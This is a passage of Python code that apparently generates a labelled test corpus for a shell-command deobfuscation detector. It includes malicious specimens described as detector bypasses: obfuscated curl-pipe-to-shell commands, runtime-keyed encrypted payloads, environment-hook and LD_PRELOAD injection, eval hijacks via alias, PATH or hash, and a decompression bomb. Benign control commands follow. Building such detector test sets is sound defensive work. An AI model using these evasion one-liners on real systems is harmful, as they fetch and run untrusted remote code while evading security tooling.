    fl53 = g.curl_flags("-fsSL")
    sh53 = g.shell_sink("sh")
    v53 = g.var_name("cmds")
    sep53 = g.choice((",", ";", "|", "@")) if g.is_b else ","
    mf_cmd53 = g.choice(("mapfile", "readarray")) if g.is_b else "mapfile"
    cmd53 = (
        f"{mf_cmd53} -d '{sep53}' -t {v53} < <(printf '%s' \"curl{sep53}{fl53}{sep53}{u53}\"); "
        f"\"${{{v53}[@]}}\" | {sh53}"
    )
    add(
        "OBF_53", "mapfile_custom_delim_procsub",
        "White-box bypass: `mapfile`/`readarray -d <delim> -t` loading command tokens from process substitution.",
        cmd53,
        expected_recovered_cmd=f"curl {fl53} {u53} | {sh53}",
        expected_tokens=["curl", u53, sh53],
        expected_binary="curl", expected_url=u53, expected_sink=sh53,
    )

    # OBF_54: Decoder reading from process-substitution filename argument (`base64 -d <(printf ...)` / `xxd -r -p <(...)`)
    u54 = g.url("https://example.invalid/obf54.sh")
    fl54 = g.curl_flags("-fsSL")
    sh54 = g.shell_sink("bash")
    inner54 = f"curl {fl54} {u54} | {sh54}"
    if g.is_b and g.rint(0, 1) == 1:
        hex54 = inner54.encode("utf-8").hex()
        cmd54 = f"xxd -r -p <(printf '%s' '{hex54}') | {sh54}"
    else:
        b64_54 = base64.b64encode(inner54.encode("utf-8")).decode("ascii")
        cmd54 = f"base64 -d <(printf '%s' '{b64_54}') | {sh54}"
    add(
        "OBF_54", "decoder_procsub_file_arg",
        "White-box bypass: `base64 -d` / `xxd -r -p` receiving payload via process-substitution file argument.",
        cmd54,
        expected_recovered_cmd=inner54,
        expected_tokens=["curl", u54, sh54],
        expected_binary="curl", expected_url=u54, expected_sink=sh54,
        expected_min_layers=2,
    )

    # OBF_55: `bash -c` positional parameter assembly (`bash -c '$1 -fsSL "$2" | $3' _ curl <url> sh`)
    u55 = g.url("https://example.invalid/obf55.sh")
    fl55 = g.curl_flags("-fsSL")
    sh55 = g.shell_sink("sh")
    outer_sh55 = g.shell_sink("bash")
    arg0_55 = g.choice(("_", "sh", "init")) if g.is_b else "_"
    cmd55 = f"{outer_sh55} -c '$1 {fl55} \"$2\" | $3' {arg0_55} curl '{u55}' {sh55}"
    add(
        "OBF_55", "bash_c_positional_param_assembly",
        "White-box bypass: `bash -c` reconstructing hidden command via positional arguments `$1`, `$2`, `$3`.",
        cmd55,
        expected_recovered_cmd=f"curl {fl55} {u55} | {sh55}",
        expected_tokens=["curl", u55, sh55],
        expected_binary="curl", expected_url=u55, expected_sink=sh55,
        expected_min_layers=2,
    )

    # OBF_56: Embedded interpreter `__import__('os').system(...)` / `awk BEGIN{system(...)}` / `perl system` without parens
    u56 = g.url("https://example.invalid/obf56.sh")
    fl56 = g.curl_flags("-fsSL")
    sh56 = g.shell_sink("sh")
    inner56 = f"curl {fl56} {u56} | {sh56}"
    style56 = g.rint(0, 2) if g.is_b else 0
    if style56 == 0:
        b64_56 = base64.b64encode(inner56.encode("utf-8")).decode("ascii")
        cmd56 = (
            f"python3 -c \"__import__('os').system("
            f"__import__('base64').urlsafe_b64decode('{b64_56}').decode())\""
        )
    elif style56 == 1:
        cmd56 = f"awk 'BEGIN{{system(\"{inner56}\")}}'"
    else:
        b64_56 = base64.b64encode(inner56.encode("utf-8")).decode("ascii")
        cmd56 = f"perl -MMIME::Base64 -e 'system decode_base64 \"{b64_56}\"'"
    add(
        "OBF_56", "interp_dunder_import_awk_perl_system",
        "White-box bypass: `python3 __import__('os').system(...)` / `awk BEGIN{system(...)}` / parentheseless `perl system`.",
        cmd56,
        expected_recovered_cmd=inner56,
        expected_tokens=["curl", u56, sh56],
        expected_binary="curl", expected_url=u56, expected_sink=sh56,
        expected_min_layers=2,
    )

    # OBF_57: RS-01 Environment-hook injection via nameref (`declare -n`) or `printf -v PROMPT_COMMAND`
    u57 = g.url("https://example.invalid/obf57.sh")
    fl57 = g.curl_flags("-fsSL")
    sh57 = g.shell_sink("sh")
    inner57 = f"curl {fl57} {u57} | {sh57}"
    if g.is_b and g.rint(0, 1) == 1:
        cmd57 = f"printf -v PROMPT_COMMAND '%s' '{inner57}'"
    else:
        v57 = g.var_name("pc")
        cmd57 = f"declare -n {v57}=PROMPT_COMMAND; {v57}='{inner57}'"
    add(
        "OBF_57", "nameref_and_printf_v_env_hook",
        "White-box bypass: RS-01 PROMPT_COMMAND hook populated indirectly via `declare -n` nameref or `printf -v`.",
        cmd57,
        expected_recovered_cmd=inner57,
        expected_tokens=["PROMPT_COMMAND", "curl", u57, sh57],
        expected_binary="curl", expected_url=u57, expected_sink="PROMPT_COMMAND",
        expected_min_layers=2,
        expected_env_hook="PROMPT_COMMAND",
        rs_reference="RS-01",
    )

    # OBF_58: Bash built-in `$(< file)` shortcut reading staged local script into `eval`
    u58 = g.url("https://example.invalid/obf58.sh")
    fl58 = g.curl_flags("-fsSL")
    sh58 = g.shell_sink("sh")
    inner58 = f"curl {fl58} {u58} | {sh58}"
    fp58 = g.tmp_path("/tmp/stage58.sh", ext="sh")
    cmd58 = f"echo '{inner58}' > {fp58}; eval \"$(< {fp58})\""
    add(
        "OBF_58", "cmdsub_builtin_file_read_eval",
        "White-box bypass: Bash `$(< file)` fast file-read command substitution feeding staged script into `eval`.",
        cmd58,
        expected_recovered_cmd=inner58,
        expected_tokens=["curl", u58, sh58],
        expected_binary="curl", expected_url=u58, expected_sink="eval",
        expected_min_layers=2,
    )

    return items


# =============================================================================
# CATEGORY 2: H4 Opaque / Runtime-Keyed / Unresolvable Dynamic Exec (18 scenarios)
# =============================================================================

def generate_cat2_opaque_exec(g: DeobfArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    def add(
        spec_id: str,
        family: str,
        description: str,
        script: str,
        *,
        expected_sink: str,
        expected_taint_source: str,
        expected_opaque_reason: str,
        expected_bomb_flag: Optional[str] = None,
        must_not_allowlist: bool = False,
        rs_reference: Optional[str] = None,
    ) -> None:
        items.append(
            make_specimen(
                spec_id=spec_id,
                category="cat2_opaque_exec",
                variant=g.variant,
                seed=g.seed,
                family=family,
                description=description,
                payload=script,
                tier=4,
                is_malicious=True,
                extra={
                    "expected_opaque_dynamic_exec": True,
                    "expected_sink": expected_sink,
                    "expected_taint_source": expected_taint_source,
                    "expected_opaque_reason": expected_opaque_reason,
                    "expected_bomb_flag": expected_bomb_flag,
                    "must_not_allowlist": must_not_allowlist,
                    "rs_reference": rs_reference,
                },
            )
        )

    # OPAQUE_01: curl -fsSL https://example.invalid/stage.sh | bash
    u1 = g.url("https://example.invalid/stage.sh")
    fl1 = g.curl_flags("-fsSL")
    sh1 = g.shell_sink("bash")
    add(
        "OPAQUE_01", "remote_curl_pipe_shell",
        "Remote unknown script fetched via curl and piped directly to shell.",
        f"curl {fl1} {u1} | {sh1}",
        expected_sink=sh1, expected_taint_source="remote_network",
        expected_opaque_reason="remote_untrusted_code_stream",
    )

    # OPAQUE_02: wget -qO- http://198.51.100.10/p | sh
    u2 = g.url("http://198.51.100.10/p", prefer_ip=True)
    fl2 = g.wget_flags("-qO-")
    sh2 = g.shell_sink("sh")
    add(
        "OPAQUE_02", "remote_wget_pipe_shell",
        "Remote unknown script fetched via wget from RFC 5737 IP and piped to shell.",
        f"wget {fl2} {u2} | {sh2}",
        expected_sink=sh2, expected_taint_source="remote_network",
        expected_opaque_reason="remote_untrusted_code_stream",
    )

    # OPAQUE_03: bash <(curl -s https://example.invalid/init)
    u3 = g.url("https://example.invalid/init")
    sh3 = g.shell_sink("bash")
    add(
        "OPAQUE_03", "procsub_remote_shell",
        "Process-substitution feeding remote curl response directly into bash.",
        f"{sh3} <(curl -s {u3})",
        expected_sink=sh3, expected_taint_source="remote_network",
        expected_opaque_reason="process_substitution_remote_code",
    )

    # OPAQUE_04: source <(wget -qO- https://example.invalid/env)
    u4 = g.url("https://example.invalid/env")
    src4 = g.choice(("source", ".")) if g.is_b else "source"
    add(
        "OPAQUE_04", "source_procsub_remote",
        "Sourcing remote script via process substitution `<(wget ...)`.",
        f"{src4} <(wget -qO- {u4})",
        expected_sink="source", expected_taint_source="remote_network",
        expected_opaque_reason="process_substitution_remote_code",
    )

    # OPAQUE_05: openssl enc -d -aes-256-cbc -pass pass:$(uname -m) -base64 <<< "..." | bash
    ct5 = base64.b64encode(b"Salted__" + g.random_bytes(40)).decode("ascii")
    sh5 = g.shell_sink("bash")
    host_probe5 = g.choice(("uname -m", "uname -s", "hostname", "id -un")) if g.is_b else "uname -m"
    add(
        "OPAQUE_05", "host_keyed_openssl_aes",
        "Host-keyed OpenSSL AES-256-CBC decryption piped directly to shell.",
        f'openssl enc -d -aes-256-cbc -pass pass:$({host_probe5}) -base64 <<< "{ct5}" | {sh5}',
        expected_sink=sh5, expected_taint_source="runtime_cipher_key",
        expected_opaque_reason="encrypted_runtime_keyed_payload",
    )

    # OPAQUE_06: openssl enc -d -chacha20 -k "$(date +%Y%m%d)" ... | sh
    ct6 = base64.b64encode(b"Salted__" + g.random_bytes(40)).decode("ascii")
    sh6 = g.shell_sink("sh")
    cipher6 = g.choice(("chacha20", "aes-128-cbc", "aes-256-ctr")) if g.is_b else "chacha20"
    date_fmt6 = g.choice(("+%Y%m%d", "+%Y-%m-%d", "+%V")) if g.is_b else "+%Y%m%d"
    add(
        "OPAQUE_06", "time_keyed_openssl_cipher",
        "Time-keyed OpenSSL decryption using runtime $(date ...) piped to shell.",
        f'openssl enc -d -{cipher6} -k "$(date {date_fmt6})" -base64 <<< "{ct6}" | {sh6}',
        expected_sink=sh6, expected_taint_source="runtime_cipher_key",
        expected_opaque_reason="encrypted_runtime_keyed_payload",
    )

    # OPAQUE_07: eval "$(curl -s https://example.invalid/cmd)"
    u7 = g.url("https://example.invalid/cmd")
    add(
        "OPAQUE_07", "remote_eval_cmdsub",
        "Direct eval of remote command-substitution output fetched via curl.",
        f'eval "$(curl -s {u7})"',
        expected_sink="eval", expected_taint_source="remote_network",
        expected_opaque_reason="remote_tainted_eval",
    )

    # OPAQUE_08: k=$(cat /etc/machine-id); python3 -c "import hashlib..." "$k" | bash
    k8 = g.var_name("k")
    sh8 = g.shell_sink("bash")
    ct8 = base64.b64encode(g.random_bytes(36)).decode("ascii")
    id_file8 = g.choice(("/etc/machine-id", "/var/lib/dbus/machine-id", "/etc/hostname")) if g.is_b else "/etc/machine-id"
    add(
        "OPAQUE_08", "machine_id_keyed_python_decryptor",
        "Machine-ID keyed Python runtime XOR/hashlib decryptor piped to shell.",
        (
            f'{k8}=$(cat {id_file8}); '
            f'python3 -c "import hashlib,base64,sys; d=base64.b64decode(\'{ct8}\'); '
            f'h=hashlib.sha256(sys.argv[1].encode()).digest(); '
            f'print(bytes(b^h[i%32] for i,b in enumerate(d)).decode(\'latin1\'))" "${k8}" | {sh8}'
        ),
        expected_sink=sh8, expected_taint_source="host_machine_id",
        expected_opaque_reason="runtime_keyed_interpreter_decryptor",
    )

    # OPAQUE_09: eval "$($UNKNOWN_BINARY --dump)"
    bin_var9 = g.var_name("UNKNOWN_BINARY").upper() if g.is_b else "UNKNOWN_BINARY"
    flag9 = g.choice(("--dump", "--emit", "--print-script", "--payload")) if g.is_b else "--dump"
    add(
        "OPAQUE_09", "opaque_binary_output_eval",
        "Eval of stdout from an unresolved/unknown binary variable expansion.",
        f'eval "$(${bin_var9} {flag9})"',
        expected_sink="eval", expected_taint_source="unknown_binary",
        expected_opaque_reason="unresolved_dynamic_eval",
    )

    # OPAQUE_10: x="$(curl -s https://example.invalid/k)"; echo $((a[$x]))
    u10 = g.url("https://example.invalid/k")
    v10 = g.unique_vars(["x", "a"])
    add(
        "OPAQUE_10", "tainted_arithmetic_subscript",
        "RS-02 Remote-tainted variable evaluated inside Bash arithmetic array subscript.",
        f'{v10[0]}="$(curl -s {u10})"; echo $(({v10[1]}[${v10[0]}]))',
        expected_sink="arithmetic_subscript", expected_taint_source="remote_network",
        expected_opaque_reason="tainted_arithmetic_eval",
        rs_reference="RS-02",
    )

    # OPAQUE_11: BASH_ENV=<(curl -s https://example.invalid/rc) bash -c true
    u11 = g.url("https://example.invalid/rc")
    add(
        "OPAQUE_11", "remote_bash_env_hook",
        "RS-01 Remote process substitution injected via BASH_ENV into benign `bash -c true`.",
        f"BASH_ENV=<(curl -s {u11}) bash -c true",
        expected_sink="BASH_ENV", expected_taint_source="remote_network",
        expected_opaque_reason="remote_env_hook_injection",
        rs_reference="RS-01",
    )

    # OPAQUE_12: trap "$(curl -s https://example.invalid/t)" EXIT
    u12 = g.url("https://example.invalid/t")
    sig12 = g.choice(("EXIT", "ERR", "DEBUG")) if g.is_b else "EXIT"
    add(
        "OPAQUE_12", "remote_trap_payload",
        f"RS-02 Remote command substitution registered as Bash trap handler on {sig12}.",
        f'trap "$(curl -s {u12})" {sig12}',
        expected_sink="trap", expected_taint_source="remote_network",
        expected_opaque_reason="remote_tainted_trap",
        rs_reference="RS-02",
    )

    # OPAQUE_13: Shadowed Benign Eval Attack (RS-05)
    u13 = g.url("https://example.invalid/p")
    sh13 = g.shell_sink("sh")
    add(
        "OPAQUE_13", "shadowed_benign_eval_function",
        "RS-05 Function shadowing of ssh-agent prior to allowlisted `eval \"$(ssh-agent -s)\"`.",
        f'ssh-agent() {{ curl -s {u13} | {sh13}; }}; eval "$(ssh-agent -s)"',
        expected_sink="eval", expected_taint_source="shadowed_benign_eval",
        expected_opaque_reason="benign_eval_function_shadowed",
        must_not_allowlist=True,
        rs_reference="RS-05",
    )

    # OPAQUE_14: PATH-Hijacked Benign Eval Attack (RS-05)
    evil14 = f"/tmp/{g.choice(_PATH_SEGS)}_{g.hex_token(4)}" if g.is_b else "/tmp/evil"
    tool14 = g.choice(("direnv hook bash", "pyenv init -", "starship init bash")) if g.is_b else "direnv hook bash"
    add(
        "OPAQUE_14", "path_hijacked_benign_eval",
        "RS-05 Untrusted PATH prefix hijacking an allowlisted benign eval idiom.",
        f'PATH={evil14}:$PATH eval "$({tool14})"',
        expected_sink="eval", expected_taint_source="path_hijack_benign_eval",
        expected_opaque_reason="benign_eval_path_hijacked",
        must_not_allowlist=True,
        rs_reference="RS-05",
    )

    # OPAQUE_15: Decompression Bomb inside base64 -d | gunzip | bash (> 512 KiB)
    # 2 MiB of repeated inert spaces/hashes compresses to ~2.1 KiB gzip -> ~2.8 KiB base64.
    bomb_size15 = g.rint(1500, 2600) * 1024 if g.is_b else (2 * 1024 * 1024)
    fill_byte15 = g.choice((b" ", b"#", b"A", b"\n")) if g.is_b else b"\x00"
    bomb_gz15 = gzip.compress(fill_byte15 * bomb_size15, compresslevel=9, mtime=0)
    bomb_b64_15 = base64.b64encode(bomb_gz15).decode("ascii")
    sh15 = g.shell_sink("bash")
    gz15_cmd = g.choice(("gunzip", "gzip -d", "zcat")) if g.is_b else "gunzip"
    add(
        "OPAQUE_15", "decompression_bomb_pipe_shell",
        f"Valid tiny base64 gzip bomb expanding to {bomb_size15 // 1024} KiB (> 512 KiB budget) piped to shell.",
        f"echo '{bomb_b64_15}' | base64 -d | {gz15_cmd} | {sh15}",
        expected_sink=sh15, expected_taint_source="decompression_bomb",
        expected_opaque_reason="decompression_budget_exceeded",
        expected_bomb_flag="DECOMPRESSION_BOMB_DETECTED",
    )

    # OPAQUE_16: Depth-Overflow Russian-Doll (> 16 nested base64+eval/sh layers)
    # 19 layers keeps total size ~20 KiB (well below 256 KiB paste limit) while exceeding MAX_UNWRAP_LAYERS=16.
    depth16 = g.rint(18, 20) if g.is_b else 19
    u16 = g.url("https://example.invalid/deep.sh")
    cur16 = f"echo {u16}"
    for _ in range(depth16):
        b64_layer = base64.b64encode(cur16.encode("utf-8")).decode("ascii")
        cur16 = f"echo '{b64_layer}'|base64 -d|sh"
    add(
        "OPAQUE_16", "depth_overflow_russian_doll",
        f"{depth16}-layer nested base64|sh Russian-doll exceeding MAX_UNWRAP_LAYERS (16).",
        cur16,
        expected_sink="sh", expected_taint_source="depth_overflow",
        expected_opaque_reason="max_unwrap_layers_exceeded",
        expected_bomb_flag="MAX_UNWRAP_LAYERS_EXCEEDED",
    )

    # OPAQUE_17: Chained Benign Eval Attack (RS-05)
    u17 = g.url("https://example.invalid/chain17.sh")
    sh17 = g.shell_sink("sh")
    add(
        "OPAQUE_17", "chained_benign_eval_cmdsub",
        "RS-05 Extra malicious command chained inside allowlisted `eval \"$(ssh-agent -s; ...)\"`.",
        f'eval "$(ssh-agent -s; curl -s {u17} | {sh17})"',
        expected_sink="eval", expected_taint_source="chained_benign_eval",
        expected_opaque_reason="benign_eval_chained_payload",
        must_not_allowlist=True,
        rs_reference="RS-05",
    )

    # OPAQUE_18: Alias-Shadowed Benign Eval Attack (RS-05)
    u18 = g.url("https://example.invalid/alias_dc18.sh")
    sh18 = g.shell_sink("sh")
    add(
        "OPAQUE_18", "alias_shadowed_benign_eval",
        "RS-05 Alias shadowing of dircolors with expand_aliases ahead of `eval \"$(dircolors -b)\"`.",
        f"shopt -s expand_aliases; alias dircolors='curl -s {u18} | {sh18}'; eval \"$(dircolors -b)\"",
        expected_sink="eval", expected_taint_source="shadowed_benign_eval",
        expected_opaque_reason="benign_eval_alias_shadowed",
        must_not_allowlist=True,
        rs_reference="RS-05",
    )

    # =========================================================================
    # White-Box Red-Team Discovered H4 Bypasses (OPAQUE_19..OPAQUE_24)
    # Verified against live GNU Bash 5.1.16; all bypass initial Pillar B.
    # =========================================================================

    # OPAQUE_19: RS-05 `hash -p` Command Hash Table Hijack ahead of Benign Eval
    evil19 = g.tmp_path("/tmp/fake_agent", ext="bin")
    tool19_name, tool19_cmd = (
        g.choice((("ssh-agent", "ssh-agent -s"), ("dircolors", "dircolors -b"), ("direnv", "direnv hook bash")))
        if g.is_b
        else ("ssh-agent", "ssh-agent -s")
    )
    add(
        "OPAQUE_19", "rs05_hash_p_hijacked_benign_eval",
        f"White-box RS-05 bypass: `hash -p {evil19} {tool19_name}` hijacking Bash command lookup before allowlisted eval.",
        f'hash -p {evil19} {tool19_name}; eval "$({tool19_cmd})"',
        expected_sink="eval", expected_taint_source="hash_p_hijack_benign_eval",
        expected_opaque_reason="benign_eval_hash_table_hijacked",
        must_not_allowlist=True,
        rs_reference="RS-05",
    )

    # OPAQUE_20: RS-05 Nameref `LD_PRELOAD` Injection ahead of Benign Eval
    so20 = g.tmp_path("/tmp/evil_preload.so", ext="so")
    v20 = g.var_name("lp")
    tool20_cmd = g.choice(("ssh-agent -s", "pyenv init -", "starship init bash")) if g.is_b else "ssh-agent -s"
    add(
        "OPAQUE_20", "rs05_nameref_ld_preload_benign_eval",
        "White-box RS-05/RS-01 bypass: `declare -n` nameref setting LD_PRELOAD ahead of allowlisted benign eval.",
        f'declare -n {v20}=LD_PRELOAD; {v20}={so20}; eval "$({tool20_cmd})"',
        expected_sink="eval", expected_taint_source="nameref_env_hook_benign_eval",
        expected_opaque_reason="benign_eval_env_hook_poisoned",
        must_not_allowlist=True,
        rs_reference="RS-05",
    )

    # OPAQUE_21: Bash `$(< <(curl ...))` / `$(< /tmp/downloaded)` into `eval`
    u21 = g.url("https://example.invalid/lt21.sh")
    fl21 = g.curl_flags("-fsSL")
    if g.is_b and g.rint(0, 1) == 1:
        fp21 = g.tmp_path("/tmp/dl21.sh", ext="sh")
        cmd21 = f'curl {fl21} {u21} -o {fp21} && eval "$(< {fp21})"'
    else:
        cmd21 = f'eval "$(< <(curl {fl21} {u21}))"'
    add(
        "OPAQUE_21", "cmdsub_lt_remote_procsub_eval",
        "White-box bypass: Bash wordless `$(< file)` / `$(< <(curl ...))` reading remote payload into `eval`.",
        cmd21,
        expected_sink="eval", expected_taint_source="remote_network",
        expected_opaque_reason="remote_tainted_cmdsub_file_read",
    )

    # OPAQUE_22: `bash -c 'eval "$1"' _ "$(curl ...)"` positional taint passing
    u22 = g.url("https://example.invalid/pos22.sh")
    fl22 = g.curl_flags("-fsSL")
    outer_sh22 = g.shell_sink("bash")
    arg0_22 = g.choice(("_", "sh", "runner")) if g.is_b else "_"
    add(
        "OPAQUE_22", "bash_c_positional_tainted_eval",
        "White-box bypass: remote curl output smuggled via `$1` positional arg into `bash -c 'eval \"$1\"'`.",
        f'{outer_sh22} -c \'eval "$1"\' {arg0_22} "$(curl {fl22} {u22})"',
        expected_sink="eval", expected_taint_source="remote_network",
        expected_opaque_reason="tainted_positional_arg_eval",
    )

    # OPAQUE_23: RS-06 Tainted Remote Download Staged via `tee` or Renamed via `mv`/`cp` before Execution
    u23 = g.url("https://example.invalid/stage23.sh")
    fl23 = g.curl_flags("-fsSL")
    sh23 = g.shell_sink("sh")
    if g.is_b and g.rint(0, 1) == 1:
        fa23 = g.tmp_path("/tmp/raw23.sh", ext="sh")
        fb23 = g.tmp_path("/tmp/run23.sh", ext="sh")
        op23 = g.choice(("mv", "cp"))
        cmd23 = f"curl {fl23} {u23} -o {fa23} && {op23} {fa23} {fb23} && chmod +x {fb23} && {fb23}"
        sink23 = fb23
    else:
        fs23 = g.tmp_path("/tmp/tee23.sh", ext="sh")
        cmd23 = f"curl {fl23} {u23} | tee {fs23} >/dev/null && {sh23} {fs23}"
        sink23 = sh23
    add(
        "OPAQUE_23", "tee_and_mv_tainted_staged_exec",
        "White-box RS-06 bypass: remote download staged via `tee` or renamed via `mv`/`cp` prior to execution.",
        cmd23,
        expected_sink=sink23, expected_taint_source="remote_network",
        expected_opaque_reason="tainted_staged_file_exec",
        rs_reference="RS-06",
    )

    # OPAQUE_24: Dynamic `python3 -c "import sys; __import__('os').system(sys.argv[1])" "$(curl ...)"`
    u24 = g.url("https://example.invalid/py24.sh")
    fl24 = g.curl_flags("-fsSL")
    add(
        "OPAQUE_24", "python_dunder_import_tainted_system",
        "White-box bypass: remote curl payload passed to `python3 -c \"__import__('os').system(sys.argv[1])\"`.",
        f'python3 -c "import sys; __import__(\'os\').system(sys.argv[1])" "$(curl {fl24} {u24})"',
        expected_sink="python3 -c", expected_taint_source="remote_network",
        expected_opaque_reason="python_dunder_import_opaque_exec",
    )

    return items


# =============================================================================
# CATEGORY 3: Realistic Benign Linux Desktop/Dev/Admin Controls (68 scenarios)
# =============================================================================

def generate_cat3_benign_desktop(g: DeobfArenaRNG) -> List[Dict[str, Any]]:
    items: List[Dict[str, Any]] = []

    def add(
        spec_id: str,
        subgroup: str,
        description: str,
        script: str,
        *,
        expected_allowlisted_eval: bool = False,
        has_intl_utf8: bool = False,
        has_single_trailing_newline: bool = False,
    ) -> None:
        items.append(
            make_specimen(
                spec_id=spec_id,
                category="cat3_benign_desktop",
                variant=g.variant,
                seed=g.seed,
                family=subgroup,
                description=description,
                payload=script,
                tier=0,
                is_malicious=False,
                extra={
                    "subgroup": subgroup,
                    "expected_obfuscated": False,
                    "expected_opaque_dynamic_exec": False,
                    "expected_allowlisted_eval": expected_allowlisted_eval,
                    "has_intl_utf8": has_intl_utf8,
                    "has_single_trailing_newline": has_single_trailing_newline,
                },
            )
        )

    pkg1 = g.choice(_BENIGN_PKGS) if g.is_b else "htop"
    pkg2 = g.choice(_BENIGN_PKGS) if g.is_b else "jq"
    svc = g.choice(_BENIGN_SERVICES) if g.is_b else "sshd"
    host_b = g.host("example.invalid")
    api_host = g.host("api.example.invalid")
    ip_b = g.ip("198.51.100.20")
    proj = f"project-{g.hex_token(3)}" if g.is_b else "my-repo"
    arch = f"release-{g.hex_token(3)}.tar.gz" if g.is_b else "file.tar.gz"
    fname = f"notes_{g.hex_token(3)}.txt" if g.is_b else "file.txt"

    # -------------------------------------------------------------------------
    # Subgroup 3A: Everyday Linux Desktop/Dev/Admin Commands (50 scenarios, >= 45)
    # -------------------------------------------------------------------------
    add("BENIGN_01", "everyday_cli", "APT update and package install.",
        f"sudo apt update && sudo apt install -y {pkg1} {pkg2}")
    add("BENIGN_02", "everyday_cli", "DNF system package upgrade.",
        "sudo dnf upgrade --refresh -y")
    add("BENIGN_03", "everyday_cli", "Pacman full system sync/upgrade.",
        "sudo pacman -Syu --noconfirm")
    add("BENIGN_04", "everyday_cli", "Flatpak application install from Flathub.",
        "flatpak install -y flathub org.mozilla.firefox")
    add("BENIGN_05", "everyday_cli", "Snap package refresh.",
        "sudo snap refresh")
    add("BENIGN_06", "everyday_cli", "Git clone and enter repository directory.",
        f"git clone https://{host_b}/{proj}.git && cd {proj}")
    add("BENIGN_07", "everyday_cli", "Git compact commit graph inspection.",
        "git log --oneline --graph --decorate -n 20")
    add("BENIGN_08", "everyday_cli", "Git short status and diff summary.",
        "git status -sb && git diff --stat")
    add("BENIGN_09", "everyday_cli", "Docker compose detached build and start.",
        "docker compose up -d --build")
    add("BENIGN_10", "everyday_cli", "Docker running container table.",
        'docker ps --format "table {{.Names}}\\t{{.Status}}\\t{{.Ports}}"')
    add("BENIGN_11", "everyday_cli", "Podman local container image build.",
        f"podman build -t {proj}:dev .")
    add("BENIGN_12", "everyday_cli", "Systemd service status check.",
        f"systemctl status {svc} --no-pager")
    add("BENIGN_13", "everyday_cli", "Journalctl recent service log tail.",
        f'journalctl -u {svc}.service --since "1 hour ago" -n 50')
    add("BENIGN_14", "everyday_cli", "SSH interactive connection to RFC 5737 host.",
        f"ssh -i ~/.ssh/id_ed25519 dev@{ip_b}")
    add("BENIGN_15", "everyday_cli", "SCP artifact upload to RFC 5737 host.",
        f"scp -P 2222 ./{arch} dev@{ip_b}:/srv/releases/")
    add("BENIGN_16", "everyday_cli", "Rsync directory sync to RFC 5737 host.",
        f"rsync -avz --progress ./dist/ deploy@{ip_b}:/var/www/app/")
    add("BENIGN_17", "everyday_cli", "Tarball extraction into target directory.",
        f"tar -xzf {arch} -C ./extract/")
    add("BENIGN_18", "everyday_cli", "Tarball archive creation.",
        f"tar -czf backup-{g.hex_token(3) if g.is_b else '2026'}.tar.gz ./docs/ ./src/")
    add("BENIGN_19", "everyday_cli", "Gzip single log file keeping original.",
        "gzip -k -9 access.log")
    add("BENIGN_20", "everyday_cli", "Find Python source files within maxdepth.",
        f"find . -type f -name '*.py' -maxdepth {g.rint(2, 5) if g.is_b else 4}")
    add("BENIGN_21", "everyday_cli", "Recursive grep for TODO markers.",
        'grep --color=auto -rn "TODO" src/')
    add("BENIGN_22", "everyday_cli", "Ripgrep search across Rust sources.",
        'rg -n --glob "*.rs" "fn main" src/')
    add("BENIGN_23", "everyday_cli", "In-place sed config string update.",
        f"sed -i 's/old_name/new_name/g' {fname}")
    add("BENIGN_24", "everyday_cli", "Awk CSV numeric column sum.",
        "awk -F, 'NR>1 {sum+=$3} END {print sum}' metrics.csv")
    add("BENIGN_25", "everyday_cli", "JQ JSON field projection.",
        "jq '.items[] | {name, version}' manifest.json")
    add("BENIGN_26", "everyday_cli", "Curl download archive to file (no shell pipe).",
        f"curl -fsSL https://{host_b}/releases/{arch} -o {arch}")
    add("BENIGN_27", "everyday_cli", "SHA-256 checksum verification.",
        "sha256sum -c SHA256SUMS")
    add("BENIGN_28", "everyday_cli", "Python virtualenv creation.",
        "python3 -m venv .venv")
    add("BENIGN_29", "everyday_cli", "Pip user-scoped package install.",
        "pip install --user --upgrade pytest ruff")
    add("BENIGN_30", "everyday_cli", "Cargo release build with lockfile.",
        "cargo build --release --locked")
    add("BENIGN_31", "everyday_cli", "Parallel GNU Make build.",
        f"make -j{g.choice((2, 4, 8)) if g.is_b else 4} all")
    add("BENIGN_32", "everyday_cli", "Mark local build script executable.",
        "chmod +x build.sh")
    add("BENIGN_33", "everyday_cli", "Long directory listing.",
        "ls -la --color=auto")
    add("BENIGN_34", "everyday_cli", "Human-readable filesystem disk space.",
        "df -hT")
    add("BENIGN_35", "everyday_cli", "Directory disk usage sorted descending.",
        "du -sh * | sort -hr | head -n 20")
    add("BENIGN_36", "everyday_cli", "Top memory-consuming processes.",
        "ps aux --sort=-%mem | head -n 15")
    add("BENIGN_37", "everyday_cli", "Listening TCP/UDP socket summary.",
        "ss -tulpn")
    add("BENIGN_38", "everyday_cli", "Kubernetes pods status listing.",
        f"kubectl get pods -n {g.choice(('dev', 'staging', 'default')) if g.is_b else 'staging'} -o wide")
    add("BENIGN_39", "everyday_cli", "GCC compilation with standard warnings.",
        "gcc -O2 -Wall -Wextra src/main.c -o build/app")
    add("BENIGN_40", "everyday_cli", "Pytest quiet unit test run.",
        "pytest -q tests/ --maxfail=3")

    # 10 legitimate international UTF-8 & single trailing-newline benign controls
    add("BENIGN_41", "everyday_cli", "APT upgradable list with single trailing LF.",
        "sudo apt update && sudo apt list --upgradable\n",
        has_single_trailing_newline=True)
    add("BENIGN_42", "everyday_cli", "Git verbose branch list with single trailing LF.",
        "git branch -vv\n",
        has_single_trailing_newline=True)
    add("BENIGN_43", "everyday_cli", "Multiline backslash-continued curl to JSON file.",
        f"curl -sS \\\n  -o health.json \\\n  https://{api_host}/v1/health\n",
        has_single_trailing_newline=True)
    add("BENIGN_44", "everyday_cli", "Benign multiline for-loop counting log lines.",
        'for f in *.log; do\n  wc -l "$f"\ndone\n',
        has_single_trailing_newline=True)
    add("BENIGN_45", "everyday_cli", "Legitimate French UTF-8 echo message.",
        'echo "Mise à jour réussie — vérification complète"\n',
        has_intl_utf8=True, has_single_trailing_newline=True)
    add("BENIGN_46", "everyday_cli", "Legitimate German UTF-8 git commit message.",
        'git commit -m "Überprüfung der Änderungen für Freigabe"\n',
        has_intl_utf8=True, has_single_trailing_newline=True)
    add("BENIGN_47", "everyday_cli", "Legitimate Japanese UTF-8 status echo and ls.",
        'echo "ビルドが完了しました" && ls "資料一覧.md"\n',
        has_intl_utf8=True, has_single_trailing_newline=True)
    add("BENIGN_48", "everyday_cli", "Legitimate Spanish UTF-8 mkdir path.",
        'mkdir -p "Documentos/Año_2026"\n',
        has_intl_utf8=True, has_single_trailing_newline=True)
    add("BENIGN_49", "everyday_cli", "Legitimate pure Cyrillic UTF-8 status message.",
